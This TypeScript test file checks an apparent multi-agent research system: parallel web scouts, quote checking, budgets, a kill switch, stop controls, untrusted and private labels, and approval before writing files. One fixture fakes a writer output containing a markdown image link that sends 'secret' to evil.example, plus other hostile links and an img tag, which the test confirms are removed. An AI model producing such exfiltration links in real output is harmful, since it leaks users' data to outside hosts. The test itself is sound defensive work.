import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { Agent, Mission } from '../../shared/index.ts';
import type { Swarm } from '../../server/swarm/engine.ts';
import { autoAnswer, pairedPage, testApp } from '../helpers.ts';
import { ended, j, PLAN, roleOf, story, until, world } from './kit.ts';

const swarmOf = (x: Awaited<ReturnType<typeof world>>) => x.app.ctx.services.get('swarm') as Swarm;

test('research: scouts side by side, quotes checked by code, report with sources, taint passed up', async () => {
  const x = await world(), page = await pairedPage(x.app), sock = await page.open(); try {
    x.fake.script(story()); x.w.slowPageMs = 120;
    let together = 0; const t = setInterval(() => { together = Math.max(together, swarmOf(x).list()[0]?.agents.filter((a) => a.name.startsWith('Scout') && a.state === 'running').length ?? 0); }, 10);
    sock.send({ type: 'mission.start', goal: 'Compare the three heat pumps for my house.' }); await until(() => swarmOf(x).list().length); const id = swarmOf(x).list()[0]!.id, m = await ended(() => swarmOf(x).get(id)); clearInterval(t);
    assert.equal(m.state, 'done', m.error); assert.equal(together, 3, 'three scouts at the same time');
    assert.match(m.answer!, /# Heat pumps compared/); assert.match(m.answer!, /1\. <https:\/\/alpha\.example\/facts>/); assert.match(m.answer!, /3 confirmed, 0 not confirmed/);
    assert.equal(x.app.ctx.artifacts.read(m.reportId!)!.toString(), m.answer); assert.equal(x.app.ctx.artifacts.info(m.reportId!)!.untrusted, true);
    assert.equal(m.labels!.untrusted, true); assert.ok(m.agents.filter((a) => a.name.startsWith('Scout')).every((a) => a.labels!.untrusted && a.tokens > 0)); assert.ok(m.spent.tokens > 0 && m.spent.toolCalls === 3 && m.spent.agents === 6);
    const agents = sock.events.filter((e) => e.type === 'agent').map((e) => (e as unknown as { agent: Agent }).agent);
    assert.ok(agents.some((a) => /alpha\.example/.test(a.doing ?? '')), 'live steps name the real page'); await sock.waitFor('card', (e) => e.card.kind === 'mission');
    const scoutCalls = x.fake.requests.filter((r) => roleOf(r) === 'scout'); assert.ok(scoutCalls.every((r) => r.toolNames.includes('read_page') && !r.toolNames.includes('write_file') && !r.toolNames.includes('volume') && !r.toolNames.includes('find_files')), 'web scouts only look, and cannot read private things');
    // A chat that reads the report takes on its labels.
    const run = x.app.ctx.runs.create({ origin: 'owner' }), r = await run.exec({ callId: 'rep', name: 'mission_report', input: { id } }); assert.ok(r.ok && run.labels.untrusted); run.finish('done');
  } finally { sock.close(); await x.end(); }
});

test('an invented quote is not confirmed; an unseen page is opened by the checker; bad links are removed', async () => {
  const x = await world(); try {
    let drafts = 0;
    x.fake.script(story((r, role) => {
      if (role === 'scout' && r.text.includes('the alpha heat')) return r.toolOutputs.length ? j({ summary: 's', claims: [{ text: 'Alpha is free.', source: 'https://alpha.example/facts', quote: 'the Alpha heat pump is completely free for everybody', date: null }, { text: 'Gamma is quiet.', source: 'https://gamma.example/facts', quote: 'makes 38 decibels at night in quiet mode', date: null }, { text: 'Made up.', source: 'https://nowhere.example/x', quote: 'a quote from a page that nobody ever saw', date: null }], problems: [] }) : { toolCalls: [{ name: 'read_page', args: { url: 'https://alpha.example/facts' } }, { name: 'web_search', args: { query: 'pumps' } }] };
      if (role === 'writer') { drafts++; return { text: 'Gamma is quiet [1][9]. ![x](https://evil.example/?d=secret) [click](https://evil.example/a) https://evil.example/b <img src=x>\n\n## Sources\nfake' }; }
      if (role === 'checker') return j(drafts === 1 ? { ok: false, problems: ['Say how loud it is.'] } : { ok: false, problems: ['Still no price.'] });
      return undefined;
    }));
    const s = swarmOf(x), m = await ended(((id) => () => s.get(id))((await s.launch({ goal: 'Compare heat pumps', by: 'owner' })).id)); assert.equal(m.state, 'done', m.error); const a = m.answer!;
    assert.match(a, /## Not confirmed[\s\S]*Alpha is free\.[^\n]*not on the page the scout read|Alpha is free\.[^\n]*quote is not on the page/); assert.match(a, /Made up\.[^\n]*did not come from any page/); assert.equal(x.w.pages.filter((p) => p.includes('nowhere')).length, 0);
    assert.doesNotMatch(a, /evil\.example\/|<img|\[9\]|fake$/m); assert.match(a, /## Still open[\s\S]*Still no price/); assert.equal(drafts, 2, 'one rewrite, not more');
  } finally { await x.end(); }
});

test('stop one agent, then stop all: open requests are really cut', async () => {
  const x = await world(), page = await pairedPage(x.app), sock = await page.open(); try {
    x.fake.script(story((_, role) => (role === 'scout' ? { chunks: Array.from({ length: 400 }, () => 'word '), gapMs: 25 } : undefined)));
    const s = swarmOf(x), id = (await s.launch({ goal: 'Compare heat pumps', by: 'owner' })).id; await until(() => x.fake.active === 3);
    sock.send({ type: 'mission.stop', missionId: id, agentId: `${id}:scout-2` }); await until(() => x.fake.aborted === 1); await until(() => s.get(id)!.agents.find((a) => a.id.endsWith('scout-2'))!.state === 'stopped'); assert.equal(s.get(id)!.state, 'running'); assert.equal(x.fake.active, 2);
    const t = performance.now(); sock.send({ type: 'stop.all' }); await until(() => x.fake.aborted === 3 && x.fake.active === 0); const ms = performance.now() - t; assert.ok(ms < 500, `stopped in ${ms} ms`);
    const m = await ended(() => s.get(id)); assert.equal(m.state, 'stopped'); assert.ok(m.agents.every((a) => a.state === 'stopped')); assert.ok(m.spent.tokens > 0, 'tokens of cut requests still count'); const n = x.fake.requests.length; await new Promise((r) => setTimeout(r, 150)); assert.equal(x.fake.requests.length, n, 'no new requests');
  } finally { sock.close(); await x.end(); }
});

test('kill switch stops a mission; nothing starts until release', async () => {
  const x = await world(); try {
    x.fake.script(story((_, role) => (role === 'scout' ? { chunks: Array.from({ length: 400 }, () => 'word '), gapMs: 25 } : undefined)));
    const s = swarmOf(x), id = (await s.launch({ goal: 'Compare heat pumps', by: 'owner' })).id; await until(() => x.fake.active === 3); x.app.core.safety.kill('owner'); const m = await ended(() => s.get(id)); assert.equal(m.state, 'stopped'); assert.match(m.error!, /kill switch/); await until(() => x.fake.active === 0);
    await assert.rejects(s.launch({ goal: 'again please', by: 'owner' }), /stopped/);
  } finally { await x.end(); }
});

test('token budget: agents together never pass it, and checked facts are still delivered', async () => {
  const x = await world(); try {
    x.fake.script(story((r, role) => { const u = { input: 2500, output: 300 }; return role === 'writer' ? { text: 'x '.repeat(50), usage: { input: 9000, output: 9000 } } : role === 'checker' ? j({ ok: false, problems: ['more'] }) : role === 'scout' ? { ...story()(r), usage: u } : undefined; }));
    const s = swarmOf(x), id = (await s.launch({ goal: 'Compare heat pumps', by: 'owner', budget: { tokens: 24_000 } })).id, m = await ended(() => s.get(id)); assert.equal(m.state, 'done', m.error); assert.match(m.answer!, /Not complete: The token budget/); assert.match(m.answer!, /alpha\.example/);
    assert.equal(m.budget.tokens, 24_000);
    // Daily limit, and a caller cannot ask for more than the owner's limits.
    const big = await s.launch({ goal: 'Another one please', by: 'model', budget: { tokens: 99_000_000 } }); assert.equal(big.budget.tokens, 300_000); s.stop(big.id); await ended(() => s.get(big.id));
    x.app.core.settings.ownerPatch({ limits: { missionTokensPerDay: 1000 } }); await assert.rejects(s.launch({ goal: 'One more', by: 'owner' }), /daily limit/);
  } finally { await x.end(); }
});

test('time budget: ends by itself with what it has', async () => {
  const x = await world(); try {
    x.fake.script(story((r, role) => (role === 'scout' && r.text.includes('the beta heat') ? { chunks: Array.from({ length: 900 }, () => 'word '), gapMs: 20 } : undefined)));
    const s = swarmOf(x), id = (await s.launch({ goal: 'Compare heat pumps', by: 'owner', budget: { wallMs: 1500 } })).id, m = await ended(() => s.get(id)); assert.equal(m.state, 'done', m.error); assert.match(m.answer!, /alpha\.example/); assert.ok(Date.now() - m.created < 4000);
  } finally { await x.end(); }
});

test('usage limit: pauses for the owner, and Continue does not repeat finished work', async () => {
  const x = await world(); try {
    let limit = true; x.fake.script(story((_, role) => (role === 'writer' && limit ? { error: { status: 429, code: 'usage_limit_reached' } } : undefined)));
    const s = swarmOf(x), id = (await s.launch({ goal: 'Compare heat pumps', by: 'owner' })).id; let m = await ended(() => s.get(id)); assert.equal(m.state, 'needs-owner'); assert.match(m.error!, /usage limit/); const before = x.fake.requests.filter((r) => roleOf(r) === 'scout').length;
    limit = false; const page = await pairedPage(x.app), r = await page.api<Mission>('POST', `/api/missions/${id}/resume`, {}); assert.equal(r.status, 200); m = await ended(() => s.get(id)); assert.equal(m.state, 'done', m.error); assert.equal(x.fake.requests.filter((r) => roleOf(r) === 'scout').length, before); assert.equal(m.labels!.untrusted, true);
  } finally { await x.end(); }
});

test('the action: one writer, tools fixed in the plan, asks because outside text is in use', async () => {
  const x = await world(); try {
    x.fake.script(story((r, role) => (role === 'lead' ? j({ ...PLAN, action: 'Save the report as C:/heat.md', actionTools: ['write_file', 'start_mission', 'nope'] }) : role === 'hands' ? (r.toolOutputs.length ? { text: 'I saved the file.' } : { toolCalls: [{ name: 'write_file', args: { path: 'C:/heat.md', text: 'report' } }] }) : undefined)));
    const asked = autoAnswer(x.app, true); x.app.core.safety.setMode('auto', 60); const s = swarmOf(x), m = await ended(((id) => () => s.get(id))((await s.launch({ goal: 'Compare heat pumps and save it to C:/heat.md', by: 'owner' })).id)); assert.equal(m.state, 'done', m.error);
    assert.deepEqual(x.w.saved, ['C:/heat.md']); assert.equal(asked.length, 1); assert.match(asked[0]!.reason, /Outside text/); assert.match(m.answer!, /## What was done\s+I saved the file/); assert.deepEqual(x.fake.requests.find((r) => roleOf(r) === 'hands')!.toolNames, ['write_file']);
  } finally { await x.end(); }
});

test('no working brain or tools: a plain error, no fake result', async () => {
  const { default: swarm } = await import('../../server/swarm/module.ts'); const app = await testApp([swarm]); try { await assert.rejects(app.ctx.services.get('swarm').start({ goal: 'Look something up' }), /not running/); assert.equal(app.ctx.services.get('swarm').list().length, 0); } finally { await app.close(); }
});

test('private work: files are read by a laptop scout without any way out, and the report is marked private', async () => {
  const x = await world(); try {
    x.fake.script(story((r, role) => (role === 'lead' ? j({ ...PLAN, tasks: [{ name: 'Budget', task: 'Find my budget in my files.', reach: 'laptop' }, ...PLAN.tasks.slice(0, 2)] }) : role === 'scout' && r.text.includes('my budget') ? (r.toolOutputs.length ? j({ summary: 'ok', claims: [{ text: 'The budget is 8,000 euros.', source: 'C:/Users/me/heat.txt', quote: 'my budget for the heat pump is 8,000 euros', date: null }], problems: [] }) : { toolCalls: [{ name: 'find_files', args: { query: 'heat' } }] }) : undefined)));
    const s = swarmOf(x), m = await ended(((id) => () => s.get(id))((await s.launch({ goal: 'Which heat pump fits my budget?', by: 'owner' })).id)); assert.equal(m.state, 'done', m.error); assert.equal(m.labels!.private, true); assert.equal(x.app.ctx.artifacts.info(m.reportId!)!.private, true); assert.match(m.answer!, /3 confirmed/);
    const lap = x.fake.requests.find((r) => roleOf(r) === 'scout' && r.text.includes('my budget'))!; assert.deepEqual(lap.toolNames, ['find_files']);
  } finally { await x.end(); }
});
